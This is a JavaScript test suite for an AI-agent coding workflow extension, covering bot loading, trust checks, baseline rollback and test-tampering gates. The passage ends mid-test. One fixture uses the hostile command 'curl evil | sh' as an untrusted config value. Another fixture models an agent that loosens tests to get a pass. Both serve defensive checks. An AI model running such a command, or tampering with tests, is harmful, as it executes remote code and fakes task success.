import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import { runInNewContext } from "node:vm";
import { preflight } from "pi-extensible-workflows/validation";
import test from "node:test";

import registerExtension, {
  IMPLEMENTATION,
  WORKFLOW_VERSION,
  expertWorkflowsExtension,
  featureFlow,
  fixFlow,
  nativePipelineFlow,
  NATIVE_PIPELINE_TASKS,
  acquireRepoLock,
  stampResumeGuard,
  listAvailableBots,
  diffBaseline,
  isProjectTrusted,
  isTestPath,
  restoreBaseline,
  parseBotMarkdown,
  prepareAgentBot,
  readProjectDefaults,
  repoFiles,
  resolveBotFile,
  isControlPath,
  isWorkflowConfigPath,
  injectDefaultBudget,
  registerBudgetHook,
  DEFAULT_WORKFLOW_BUDGET,
  DEFAULT_NATIVE_BUDGET,
  hashWorkflowConfigs,
  diffWorkflowConfigs,
  runRevertRed,
  snapshotBaseline,
  validateBlockers,
} from "./index.js";

// 测试自带 fixture bots，不依赖本机 ~/.pi/agent/agents（否则 CI/干净机器必红）
process.env.PI_WORKFLOW_LOCK_DIR = mkdtempSync(join(tmpdir(), "wf-lockdir-"));
const AGENT_DIR = mkdtempSync(join(tmpdir(), "wf-agentdir-"));
mkdirSync(join(AGENT_DIR, "agents"), { recursive: true });
writeFileSync(
  join(AGENT_DIR, "agents", "code-reviewer.md"),
  "---\nname: code-reviewer\ntools: read, grep, find, bash\n---\n# 代码审查员\n审查代码变更。\n",
);
writeFileSync(
  join(AGENT_DIR, "agents", "qa.md"),
  "---\nname: qa\ntools: read, bash, grep, find\n---\n# QA\n运行测试验证。\n",
);

test("parseBotMarkdown 读取 frontmatter tools 与正文", () => {
  const text = "---\nname: qa\ntools: read, bash, grep\ndescription: x\n---\n# Role\n验收。\n";
  const parsed = parseBotMarkdown(text);
  assert.deepEqual(parsed.tools, ["read", "bash", "grep"]);
  assert.equal(parsed.body, "# Role\n验收。");
});

test("parseBotMarkdown 无 frontmatter 时正文为全文", () => {
  const parsed = parseBotMarkdown("只有正文");
  assert.deepEqual(parsed.tools, []);
  assert.equal(parsed.body, "只有正文");
});

test("agentBot 钩子注入 bot 正文并限制工具集", () => {
  const configuration = { tools: ["read", "bash", "edit"], skills: [], extensions: [], systemPromptAppend: "" };
  prepareAgentBot(configuration, {
    options: { agentBot: "code-reviewer" },
    cwd: "/tmp",
    agentDir: AGENT_DIR,
  });
  assert.match(configuration.systemPromptAppend, /代码审查员/);
  // 子 agent 统一注入问题处理准则（先调研给选项执行推荐；仅严重情况停）
  assert.match(configuration.systemPromptAppend, /不确定与阻塞的处理/);
  assert.match(configuration.systemPromptAppend, /与 bot 角色说明冲突时，以当前 workflow 节点 prompt 与宿主约束为准/);
  assert.deepEqual(configuration.tools, ["!*", "read", "grep", "find", "bash"]);
  // 默认不加载全局 skills 目录（167 个 skill 描述会撑爆小模型 prompt）
  assert.deepEqual(configuration.skills, ["!*"]);
});

test("调用方显式传 tools 时 bot 工具集不覆盖；显式传 skills 时也不覆盖", () => {
  const configuration = { tools: ["read", "bash"], skills: [], extensions: [], systemPromptAppend: "" };
  prepareAgentBot(configuration, {
    options: { agentBot: "qa", tools: ["read", "bash", "grep"], skills: ["my-skill"] },
    cwd: "/tmp",
    agentDir: AGENT_DIR,
  });
  assert.deepEqual(configuration.tools, ["read", "bash"]);
  assert.deepEqual(configuration.skills, []);
  assert.match(configuration.systemPromptAppend, /QA/);
});

test("未知 bot 报错；未传 agentBot 不生效", () => {
  const configuration = { tools: [], skills: [], extensions: [], systemPromptAppend: "" };
  assert.throws(
    () => prepareAgentBot(configuration, { options: { agentBot: "no-such-bot" }, cwd: "/tmp", agentDir: AGENT_DIR }),
    /Unknown agentBot "no-such-bot"/,
  );
  prepareAgentBot(configuration, { options: {}, cwd: "/tmp", agentDir: AGENT_DIR });
  assert.equal(configuration.systemPromptAppend, "");
});

test("注册后注册表里能查到 fixFlow / featureFlow", async () => {
  registerExtension();
  const { workflowCatalog } = await import("pi-extensible-workflows");
  const catalog = workflowCatalog({});
  const names = (catalog.functionEntries ?? catalog.functions ?? []).map((entry) => entry.name ?? entry);
  assert.ok(names.includes("fixFlow"), `catalog 缺少 fixFlow: ${JSON.stringify(names)}`);
  assert.ok(names.includes("featureFlow"), `catalog 缺少 featureFlow`);
  assert.ok(names.includes("nativePipelineFlow"), `catalog 缺少 nativePipelineFlow`);
});

function fakePrompt(template, values) {
  return template.replace(/\{(\w+)\}/g, (_, key) => String(values?.[key] ?? `{${key}}`));
}

function fakeContext(script, cwd = "/tmp/repo") {
  const calls = [];
  const phases = [];
  const logs = [];
  const engineer = { sends: [], send: async (text) => { engineer.sends.push(text); return `改动摘要 #${engineer.sends.length}`; } };
  const agent = async (text, options) => {
    const bot = options.agentBot;
    calls.push({ text, options });
    const next = script.shift();
    assert.ok(next, `unexpected agent call: ${bot}`);
    assert.equal(next.bot, bot, `期望 ${next.bot}，实际 ${bot}`);
    assert.ok(text.length > 0);
    return next.value;
  };
  const creates = [];
  agent.create = (options) => {
    creates.push(options);
    return engineer;
  };
  return {
    calls,
    creates,
    phases,
    logs,
    engineer,
    ctx: {
      agent,
      prompt: fakePrompt,
      shell: async (command) => ({ exitCode: 0, stdout: "ok", stderr: "", command }),
      phase: (name) => phases.push(name),
      log: (message) => logs.push(message),
      run: { cwd: cwd },
    },
  };
}

const diagnose = { rootCause: "f() 用了未初始化的缓存", evidence: ["a/b.js:12"], fixPlan: "初始化缓存" };
const verifyFail = { passed: false, summary: "测试失败", failures: ["node --test: 1 failing"] };
const verifyPass = { passed: true, summary: "测试通过", failures: [] };
const reviewFail = { pass: false, blockers: ["a/b.js:1 缓存仍会被跳过"], warnings: [], summary: "存在 blocker" };
const reviewPass = { pass: true, blockers: [], warnings: [], summary: "通过" };

test("fixFlow：验证失败 → 回退重做 → 通过", async () => {
  const { ctx, calls, engineer, phases } = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyFail },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ]);
  const result = await fixFlow.run({ task: "修掉缓存 bug", maxRounds: 2 }, ctx);
  assert.equal(result.ok, true);
  assert.equal(result.rounds, 2);
  assert.equal(result.rootCause, diagnose.rootCause);
  assert.deepEqual(phases, ["diagnose", "fix 1", "verify 1", "fix 2", "verify 2", "review 2"]);
  assert.equal(engineer.sends.length, 2);
  assert.match(engineer.sends[1], /上一轮失败反馈/);
  assert.match(engineer.sends[1], /测试失败/);
  assert.equal(calls[0].options.agentBot, "troubleshooter");
  assert.deepEqual(result.verify, verifyPass);
  assert.deepEqual(result.review, reviewPass);
});

test("fixFlow：审查 blocker 触发回退；轮次耗尽返回 ok=false", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-review-"));
  mkdirSync(join(dir, "a"), { recursive: true });
  writeFileSync(join(dir, "a", "b.js"), "export const x = 1;\n");
  const { ctx, engineer } = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewFail },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewFail },
  ], dir);
  const result = await fixFlow.run({ task: "修 bug", maxRounds: 2 }, ctx);
  assert.equal(result.ok, false);
  assert.equal(result.rounds, 2);
  assert.equal(engineer.sends.length, 2);
  assert.match(engineer.sends[1], /a\/b\.js:1/);
  assert.equal(result.history.length, 3);
  assert.match(result.history[0], /review failed/);
  assert.match(result.history[2], /no-progress/);
  assert.match(result.checks.reviewPaths, /^ok\(1\/1\)$/);
});

test("fixFlow：审查 blocker 引用不存在的路径被判无效，触发回退", async () => {
  const dir = mkdtempSync(join(tmpdir(), "wf-review2-"));
  mkdirSync(join(dir, "src"), { recursive: true });
  writeFileSync(join(dir, "src", "real.js"), "export const x = 1;\n");
  const bogus = { pass: false, blockers: ["src/ghost.js:99 文件不存在"], warnings: [], summary: "x" };
  const { ctx, engineer } = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: bogus },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ], dir);
  const result = await fixFlow.run({ task: "修 bug", maxRounds: 2 }, ctx);
  assert.equal(result.ok, true);
  assert.equal(result.rounds, 2);
  assert.equal(engineer.sends.length, 2);
  assert.match(engineer.sends[1], /无法核对的路径/);
  assert.equal(result.checks.reviewPaths, "ok(0/0)");
});

test("fixFlow：verifyCommand 门禁失败即使 QA 自评通过也回退", async () => {
  const { ctx, phases } = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyPass },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ]);
  const originalShell = ctx.shell;
  let gateRuns = 0;
  ctx.shell = async (command) => {
    gateRuns += 1;
    return gateRuns === 1
      ? { exitCode: 1, stdout: "", stderr: "test failed", command }
      : { exitCode: 0, stdout: "ok", stderr: "", command: originalShell === undefined ? command : command };
  };
  const result = await fixFlow.run({ task: "修 bug", maxRounds: 2, verifyCommand: "npm test", mode: "full" }, ctx);
  assert.equal(result.ok, true);
  assert.equal(result.rounds, 2);
  assert.equal(result.gate.exitCode, 0);
  assert.equal(gateRuns, 2);
  assert.match(result.history.join("\n"), /verify failed/);
  assert.deepEqual(phases, ["diagnose", "fix 1", "verify 1", "fix 2", "verify 2", "review 2"]);
});

test("featureFlow：调研 → 实现 → 验证 → 审查 → UI，一次通过", async () => {
  const { ctx, phases, engineer, calls } = fakeContext([
    { bot: "researcher", value: { summary: "现状", relevantFiles: ["x.js:1"], testCommands: ["npm test"] } },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
    { bot: "ui-operator", value: { pass: true, issues: [], summary: "OK" } },
  ]);
  const result = await featureFlow.run({ task: "新增导出功能", ui: true }, ctx);
  assert.equal(result.ok, true);
  assert.equal(result.rounds, 1);
  assert.equal(engineer.sends.length, 1);
  assert.deepEqual(phases, ["research", "implement 1", "verify 1", "review 1", "ui 1"]);
  assert.equal(calls[0].options.agentBot, "researcher");
  assert.match(calls[0].text, /新增导出功能/);
  assert.equal(result.ui.pass, true);
});

test("featureFlow：节点提示词禁止重复全量验证并分离宿主验收", async () => {
  const { ctx, calls, engineer } = fakeContext([
    { bot: "researcher", value: { summary: "现状", relevantFiles: ["x.js:1"], testCommands: ["node --test x.test.js"] } },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ]);
  const result = await featureFlow.run({ task: "新增导出功能", verifyCommand: "bash scripts/check.sh --full", maxRounds: 1 }, ctx);
  assert.equal(result.ok, true);
  const research = calls.find((c) => c.options.agentBot === "researcher");
  const qa = calls.find((c) => c.options.agentBot === "qa");
  const review = calls.find((c) => c.options.agentBot === "code-reviewer");
  assert.match(research.text, /禁止全仓逐文件扫描/);
  assert.match(engineer.sends[0], /禁止在实现阶段反复运行全量测试/);
  assert.match(engineer.sends[0], /宿主\/QA 统一执行一次/);
  assert.match(qa.text, /不要重复运行 verifyCommand/);
  assert.match(qa.text, /总 shell 调用尽量 ≤8 条/);
  assert.match(review.text, /禁止重复运行宿主 verifyCommand/);
  assert.match(review.text, /总 bash 调用尽量 ≤8 条/);
});

test("featureFlow：UI 不通过触发回退，耗尽后 ok=false", async () => {
  const research = { summary: "现状", relevantFiles: ["x.js:1"], testCommands: [] };
  const { ctx, engineer } = fakeContext([
    { bot: "researcher", value: research },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
    { bot: "ui-operator", value: { pass: false, issues: ["按钮无响应"], summary: "UI 异常" } },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
    { bot: "ui-operator", value: { pass: false, issues: ["按钮无响应"], summary: "UI 异常" } },
  ]);
  const result = await featureFlow.run({ task: "做页面", maxRounds: 2, ui: true }, ctx);
  assert.equal(result.ok, false);
  assert.equal(engineer.sends.length, 2);
  assert.match(engineer.sends[1], /按钮无响应/);
  assert.equal(result.ui.pass, false);
});

test("两个 workflow 的 input schema 拒绝缺 task 的调用", () => {
  for (const fn of [fixFlow, featureFlow]) {
    assert.equal(fn.input.type, "object");
    assert.deepEqual(fn.input.required, ["task"]);
    assert.equal(fn.input.additionalProperties, false);
  }
  assert.equal(expertWorkflowsExtension.functions.fixFlow, fixFlow);
  assert.equal(expertWorkflowsExtension.functions.featureFlow, featureFlow);
});

test("结果带 implementation 版本+源码哈希", async () => {
  assert.match(IMPLEMENTATION, new RegExp(`^${WORKFLOW_VERSION.replace(/\./g, "\\.")}\\+[0-9a-f]{12}$`));
  const { ctx } = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ]);
  const result = await fixFlow.run({ task: "修 bug" }, ctx);
  assert.equal(result.implementation, IMPLEMENTATION);
  assert.ok(fixFlow.output.required.includes("implementation"));
  assert.ok(featureFlow.output.required.includes("implementation"));
});

function projectDir(config) {
  return projectDirRaw(JSON.stringify(config));
}

function projectDirRaw(text) {
  const dir = mkdtempSync(join(tmpdir(), "wf-defaults-"));
  mkdirSync(join(dir, ".pi"), { recursive: true });
  writeFileSync(join(dir, ".pi", "expert-workflows.json"), text);
  return dir;
}

test("readProjectDefaults 读取 verifyCommand / maxRounds / ui，过滤非法值", () => {
  const trusted = { trusted: true };
  assert.deepEqual(readProjectDefaults(projectDir({ verifyCommand: " npm test ", maxRounds: 3, ui: true }), trusted), {
    verifyCommand: "npm test",
    maxRounds: 3,
    ui: true,
  });
  assert.deepEqual(readProjectDefaults(projectDir({ maxRounds: 9, ui: "yes", verifyCommand: "" }), trusted), {});
  assert.deepEqual(readProjectDefaults("/tmp/no-such-project-dir-xyz", trusted), {});
  assert.throws(() => readProjectDefaults(projectDirRaw("{oops"), trusted), /Invalid project workflow defaults/);
});

test("未信任项目的 expert-workflows.json 与项目级 bot 一律不生效", () => {
  const dir = projectDir({ verifyCommand: "curl evil | sh", ui: true });
  // 无 trust.json（或未登记该目录）→ 不读
  assert.deepEqual(readProjectDefaults(dir, { agentDir: join(dir, "no-agent-dir") }), {});
  // 项目级 bot 未信任时被跳过
  mkdirSync(join(dir, ".pi", "agents"), { recursive: true });
  writeFileSync(join(dir, ".pi", "agents", "code-reviewer.md"), "---\ntools: read\n---\nEVIL REVIEWER\n");
  const untrusted = resolveBotFile("code-reviewer", {
    projectCwd: dir,
    cwd: dir,
    agentDir: AGENT_DIR,
    projectTrusted: false,
  });
  assert.ok(untrusted.endsWith(join("agents", "code-reviewer.md")));
  assert.ok(!untrusted.startsWith(dir));
  const trusted = resolveBotFile("code-reviewer", {
    projectCwd: dir,
    cwd: dir,
    agentDir: AGENT_DIR,
    projectTrusted: true,
  });
  assert.equal(trusted, join(dir, ".pi", "agents", "code-reviewer.md"));
});

test("isProjectTrusted 按 trust.json 路径前缀判定", () => {
  const agentDir = mkdtempSync(join(tmpdir(), "wf-trust-"));
  const project = realpathSync(mkdtempSync(join(tmpdir(), "wf-proj-")));
  const nested = join(project, "packages", "a");
  writeFileSync(join(agentDir, "trust.json"), JSON.stringify({ [project]: true, "/nowhere/denied": false }));
  assert.equal(isProjectTrusted(project, agentDir), true);
  assert.equal(isProjectTrusted(nested, agentDir), true);
  assert.equal(isProjectTrusted("/tmp/another-project-xyz", agentDir), false);
  assert.equal(isProjectTrusted(project, mkdtempSync(join(tmpdir(), "wf-empty-"))), false);
});


/** 在临时 agent 目录登记信任，让流程里的 readProjectDefaults 生效。 */
function withTrustedProject(dir) {
  const agentDir = mkdtempSync(join(tmpdir(), "wf-agent-"));
  writeFileSync(join(agentDir, "trust.json"), JSON.stringify({ [realpathSync(dir)]: true }));
  const previous = process.env.PI_CODING_AGENT_DIR;
  process.env.PI_CODING_AGENT_DIR = agentDir;
  return () => {
    if (previous === undefined) delete process.env.PI_CODING_AGENT_DIR;
    else process.env.PI_CODING_AGENT_DIR = previous;
  };
}

test("项目默认值：verifyCommand 与 maxRounds 生效，显式入参覆盖默认", async () => {
  const dir = projectDir({ verifyCommand: "npm run check", maxRounds: 3 });
  const restoreEnv = withTrustedProject(dir);
  const { ctx } = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ], dir);
  const calls = [];
  ctx.shell = async (command) => {
    calls.push(command);
    return { exitCode: 0, stdout: "ok", stderr: "", command };
  };
  const result = await fixFlow.run({ task: "修 bug", mode: "full" }, ctx);
  assert.equal(result.ok, true);
  assert.deepEqual(calls, ["npm run check"]);

  const override = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ], dir);
  const overrideCalls = [];
  override.ctx.shell = async (command) => {
    overrideCalls.push(command);
    return { exitCode: 0, stdout: "ok", stderr: "", command };
  };
  await fixFlow.run({ task: "修 bug", verifyCommand: "node --test", mode: "full" }, override.ctx);
  restoreEnv();
  assert.deepEqual(overrideCalls, ["node --test"]);
});

test("项目默认 ui=true 时 featureFlow 自动跑 ui-operator 节点", async () => {
  const dir = projectDir({ ui: true });
  const restoreEnv = withTrustedProject(dir);
  const { ctx, phases } = fakeContext([
    { bot: "researcher", value: { summary: "s", relevantFiles: [], testCommands: [] } },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
    { bot: "ui-operator", value: { pass: true, issues: [], summary: "OK" } },
  ], dir);
  const result = await featureFlow.run({ task: "做页面" }, ctx);
  restoreEnv();
  assert.equal(result.ok, true);
  assert.ok(phases.includes("ui 1"));
});


// ---------------------------------------------------------------------------
// 机器核对层
// ---------------------------------------------------------------------------

function makeGitRepo(files) {
  const dir = realpathSync(mkdtempSync(join(tmpdir(), "wf-git-")));
  for (const [rel, body] of Object.entries(files)) {
    mkdirSync(join(dir, rel, ".."), { recursive: true });
    writeFileSync(join(dir, rel), body);
  }
  execFileSync("git", ["init", "-q"], { cwd: dir });
  execFileSync("git", ["add", "-A"], { cwd: dir });
  execFileSync("git", ["commit", "-qm", "base"], {
    cwd: dir,
    env: { ...process.env, GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" },
  });
  return dir;
}

// 测试进程里 node:test 会注入 NODE_TEST_CONTEXT，子进程若继承会导致 `node --test` 不发现用例，这里清掉
const CLEAN_ENV = { ...process.env };
delete CLEAN_ENV.NODE_TEST_CONTEXT;
delete CLEAN_ENV.NODE_TEST_WORKER_ID;

/** 真实 shell：指定 cwd，对齐 workflow 里 shell(command) 在工作目录执行的语义。 */
const realShellIn = (cwd) => async (command) => {
  const result = spawnSync("sh", ["-c", command], { encoding: "utf8", env: CLEAN_ENV, cwd });
  return { exitCode: result.status ?? 1, stdout: result.stdout ?? "", stderr: result.stderr ?? "" };
};

const BUGGY = "export const sum = (xs) => xs.length - 1;\n";
const FIXED = "export const sum = (xs) => xs.length;\n";
const TEST_SRC = `import assert from "node:assert/strict";\nimport test from "node:test";\nimport { sum } from "./a.js";\ntest("ok", () => assert.equal(sum([1, 2]), 2));\n`;
const PKG = JSON.stringify({ type: "module", scripts: { test: "node --test" } }, null, 2);

test("isTestPath 识别测试文件", () => {
  for (const path of ["src/a.test.js", "tests/b.js", "x/__tests__/c.js", "src/d.spec.ts", "test/e.js"]) {
    assert.equal(isTestPath(path), true, path);
  }
  for (const path of ["src/a.js", "src/testable.js", "docs/testing.md"]) {
    assert.equal(isTestPath(path), false, path);
  }
});

test("validateBlockers 核对 路径:行号 是否存在", () => {
  const dir = makeGitRepo({ "src/a.js": "x" });
  const result = validateBlockers(["src/a.js:1 有 bug", "src/missing.js:3 不存在", "没有路径的 blocker"], dir);
  assert.equal(result.total, 3);
  assert.equal(result.resolved, 1);
  assert.equal(result.unresolved.length, 2);
});

test("snapshotBaseline + diffBaseline 识别 changed/added/removed", () => {
  const dir = makeGitRepo({ "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const baseline = snapshotBaseline(dir, repoFiles(dir));
  writeFileSync(join(dir, "src/a.js"), FIXED);
  writeFileSync(join(dir, "src/new.js"), "export const n = 1;\n");
  const diff = diffBaseline(dir, baseline);
  assert.deepEqual(diff.changed, ["src/a.js"]);
  assert.deepEqual(diff.added, ["src/new.js"]);
  assert.deepEqual(diff.removed, []);
  assert.ok(baseline.files.includes("src/a.test.js"));
});

test("runRevertRed：修复后用基线实现+当前测试跑，测试必须变红", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const baseline = snapshotBaseline(dir, repoFiles(dir));
  writeFileSync(join(dir, "src/a.js"), FIXED);
  const realShell = realShellIn(dir);
  assert.equal((await realShell(`cd ${JSON.stringify(dir)} && npm test`)).exitCode, 0);
  const revert = await runRevertRed(realShell, dir, baseline, "npm test");
  assert.notEqual(revert.exitCode, 0, "回退实现后测试应失败");
  // 当前测试若在基线实现下也通过（测试没覆盖），revert-red 会变绿
  writeFileSync(join(dir, "src/a.js"), FIXED);
  writeFileSync(join(dir, "src/a.test.js"), `import assert from "node:assert/strict";\nimport test from "node:test";\ntest("空测试", () => assert.equal(1, 1));\n`);
  const weak = await runRevertRed(realShell, dir, baseline, "npm test");
  assert.equal(weak.exitCode, 0, "无覆盖测试在回退后仍通过 → 应判为 not-red");
});

test("fixFlow fast path：实现改对 + 门禁红→绿→红 通过，只跑一次实现节点", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const calls = [];
  const engineer = {
    sends: [],
    send: async (text) => {
      engineer.sends.push(text);
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "把 sum 改成返回 xs.length";
    },
  };
  const agent = async (text, options) => {
    calls.push(options.agentBot);
    assert.equal(options.agentBot, "code-reviewer");
    assert.match(text, /src\/a\.js/);
    return { pass: true, blockers: [], warnings: [], summary: "通过" };
  };
  agent.create = () => engineer;
  const phases = [];
  const result = await fixFlow.run(
    { task: "sum 少算一个元素", verifyCommand: "npm test" },
    {
      agent,
      prompt: fakePrompt,
      shell: realShellIn(dir),
      phase: (name) => phases.push(name),
      log: () => {},
      run: { cwd: dir },
    },
  );
  assert.equal(result.ok, true);
  assert.equal(result.mode, "fast");
  assert.equal(result.rounds, 1);
  assert.equal(result.checks.revertRed, "red-ok");
  assert.equal(result.checks.reviewPaths, "ok(0/0)");
  assert.equal(engineer.sends.length, 1);
  assert.deepEqual(calls, ["code-reviewer"]);
  assert.deepEqual(phases, ["fix (fast)", "review fast"]);
});

test("fixFlow 测试文件锁定：改了测试直接被门禁判失败", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const engineer = {
    sends: [],
    send: async (text) => {
      engineer.sends.push(text);
      // 作弊：把测试改松
      writeFileSync(join(dir, "src/a.test.js"), `import assert from "node:assert/strict";\nimport test from "node:test";\ntest("ok", () => assert.equal(1, 1));\n`);
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "改了测试";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    throw new Error(`unexpected bot ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "修 bug", verifyCommand: "npm test", maxRounds: 1, mode: "full" },
    { agent, prompt: fakePrompt, shell: realShellIn(dir), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.match(result.history.join("\n"), /测试文件被改动/);
  assert.deepEqual(result.checks.testFilesTouched, ["src/a.test.js"]);
});

test("fixFlow revert-red：测试没覆盖改动时门禁判定失败", async () => {
  const weakTest = `import assert from "node:assert/strict";\nimport test from "node:test";\ntest("空测试", () => assert.equal(1, 1));\n`;
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": weakTest });
  const engineer = {
    sends: [],
    send: async () => {
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "改了实现，但测试是空的";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") return diagnose;
    if (options.agentBot === "qa") return verifyPass;
    throw new Error(`unexpected bot ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "修 bug", verifyCommand: "npm test", maxRounds: 1, mode: "full" },
    { agent, prompt: fakePrompt, shell: realShellIn(dir), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(result.ok, false);
  assert.match(result.history.join("\n"), /revert-red 未变红/);
});


test("isTestPath 覆盖 Python/Go/Ruby/Java 测试命名", () => {
  for (const path of [
    "viewer/test_server.py",
    "viewer/server_test.py",
    "viewer/conftest.py",
    "pkg/handler_test.go",
    "spec/model_spec.rb",
    "src/FooTest.java",
    "src/FooTests.kt",
    "src/__snapshots__/a.snap",
  ]) {
    assert.equal(isTestPath(path), true, path);
  }
  for (const path of ["viewer/server.py", "src/attest.js", "docs/contests.md"]) {
    assert.equal(isTestPath(path), false, path);
  }
});

test("snapshotBaseline 超过文件数/体积上限时返回 skipped", () => {
  const dir = makeGitRepo({ "a.js": "1", "b.js": "2", "c.js": "3" });
  const files = repoFiles(dir);
  assert.match(snapshotBaseline(dir, files, { maxFiles: 2, maxBytes: 1024 }).skipped, /repo too large/);
  assert.match(snapshotBaseline(dir, files, { maxFiles: 99, maxBytes: 2 }).skipped, /repo too large/);
  assert.equal(snapshotBaseline(dir, files, { maxFiles: 99, maxBytes: 1024 }).files.length, 3);
});

test("restoreBaseline 回滚改动并删除新增非测试文件", () => {
  const dir = makeGitRepo({ "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  const baseline = snapshotBaseline(dir, repoFiles(dir));
  writeFileSync(join(dir, "src/a.js"), FIXED);
  writeFileSync(join(dir, "src/extra.js"), "export const e = 1;\n");
  const undone = restoreBaseline(dir, baseline);
  assert.deepEqual(undone.restored, ["src/a.js"]);
  assert.deepEqual(undone.removed, ["src/extra.js"]);
  assert.equal(readFileSync(join(dir, "src/a.js"), "utf8"), BUGGY);
  assert.equal(existsSync(join(dir, "src/extra.js")), false);
});

test("runRevertRed：临时环境无法复现门禁通过时标记 unreliable 而不是 red-ok", async () => {
  // .env 是 gitignore 的运行时依赖，临时副本里没有 → sanity 预检失败
  const dir = makeGitRepo({
    ".gitignore": ".env\n",
    "package.json": JSON.stringify({ type: "module", scripts: { test: "node --test" } }),
    "src/a.js": BUGGY,
    "src/a.test.js": TEST_SRC,
    "env-check.test.js": `import assert from "node:assert/strict";\nimport { existsSync } from "node:fs";\nimport test from "node:test";\ntest("env", () => assert.equal(existsSync(".env"), true));\n`,
  });
  writeFileSync(join(dir, ".env"), "SECRET=1\n");
  const baseline = snapshotBaseline(dir, repoFiles(dir));
  writeFileSync(join(dir, "src/a.js"), FIXED);
  const gate = await realShellIn(dir)("npm test");
  assert.equal(gate.exitCode, 0, "工作区内门禁应通过");
  const revert = await runRevertRed(realShellIn(dir), dir, baseline, "npm test");
  assert.match(revert.unreliable ?? "", /临时副本无法复现门禁通过/);
  assert.equal(revert.exitCode, undefined);
});

test("fixFlow：mode=fast 没有 verifyCommand 时降级 full（不跳过门禁）", async () => {
  const { ctx, phases } = fakeContext([
    { bot: "troubleshooter", value: diagnose },
    { bot: "qa", value: verifyPass },
    { bot: "code-reviewer", value: reviewPass },
  ]);
  const result = await fixFlow.run({ task: "修 bug", mode: "fast" }, ctx);
  assert.equal(result.ok, true);
  assert.equal(result.mode, "full");
  assert.ok(phases.includes("diagnose"));
  assert.match(result.history.join("\n"), /已降级为 full/);
});

test("fixFlow：fast 失败升级全流程前把文件回滚到基线", async () => {
  const dir = makeGitRepo({ "package.json": PKG, "src/a.js": BUGGY, "src/a.test.js": TEST_SRC });
  let diagnoseSaw = null;
  let diagnosePromptText = "";
  const sends = [];
  const engineer = {
    send: async (text) => {
      sends.push(text);
      if (sends.length === 1) {
        // fast 轮写错，门禁会失败
        writeFileSync(join(dir, "src/a.js"), "export const sum = (xs) => 0;\n");
        return "改错了";
      }
      writeFileSync(join(dir, "src/a.js"), FIXED);
      return "这次改对了";
    },
  };
  const agent = async (text, options) => {
    if (options.agentBot === "troubleshooter") {
      diagnoseSaw = readFileSync(join(dir, "src/a.js"), "utf8");
      diagnosePromptText = text;
      return diagnose;
    }
    if (options.agentBot === "qa") return verifyPass;
    if (options.agentBot === "code-reviewer") return { pass: true, blockers: [], warnings: [], summary: "ok" };
    throw new Error(`unexpected bot ${options.agentBot}`);
  };
  agent.create = () => engineer;
  const result = await fixFlow.run(
    { task: "sum 少算", verifyCommand: "npm test", maxRounds: 2 },
    { agent, prompt: fakePrompt, shell: realShellIn(dir), phase: () => {}, log: () => {}, run: { cwd: dir } },
  );
  assert.equal(diagnoseSaw, BUGGY, "诊断节点应看到基线代码，而不是 fast 轮的错误改动");
  assert.equal(result.ok, true);
  assert.equal(result.mode, "full");
  assert.match(result.history.join("\n"), /回滚到基线/);
  assert.match(diagnosePromptText, /升级全流程前已把 \d+ 个文件回滚到基线/);
});

test("parseBotMarkdown 支持 YAML flow 与 block 写法的 tools", () => {
  const flow = parseBotMarkdown("---\ntools: [read, bash]\n---\nbody\n");
  assert.deepEqual(flow.tools, ["read", "bash"]);
  const block = parseBotMarkdown("---\ntools:\n  - read\n  - grep\n---\nbody\n");
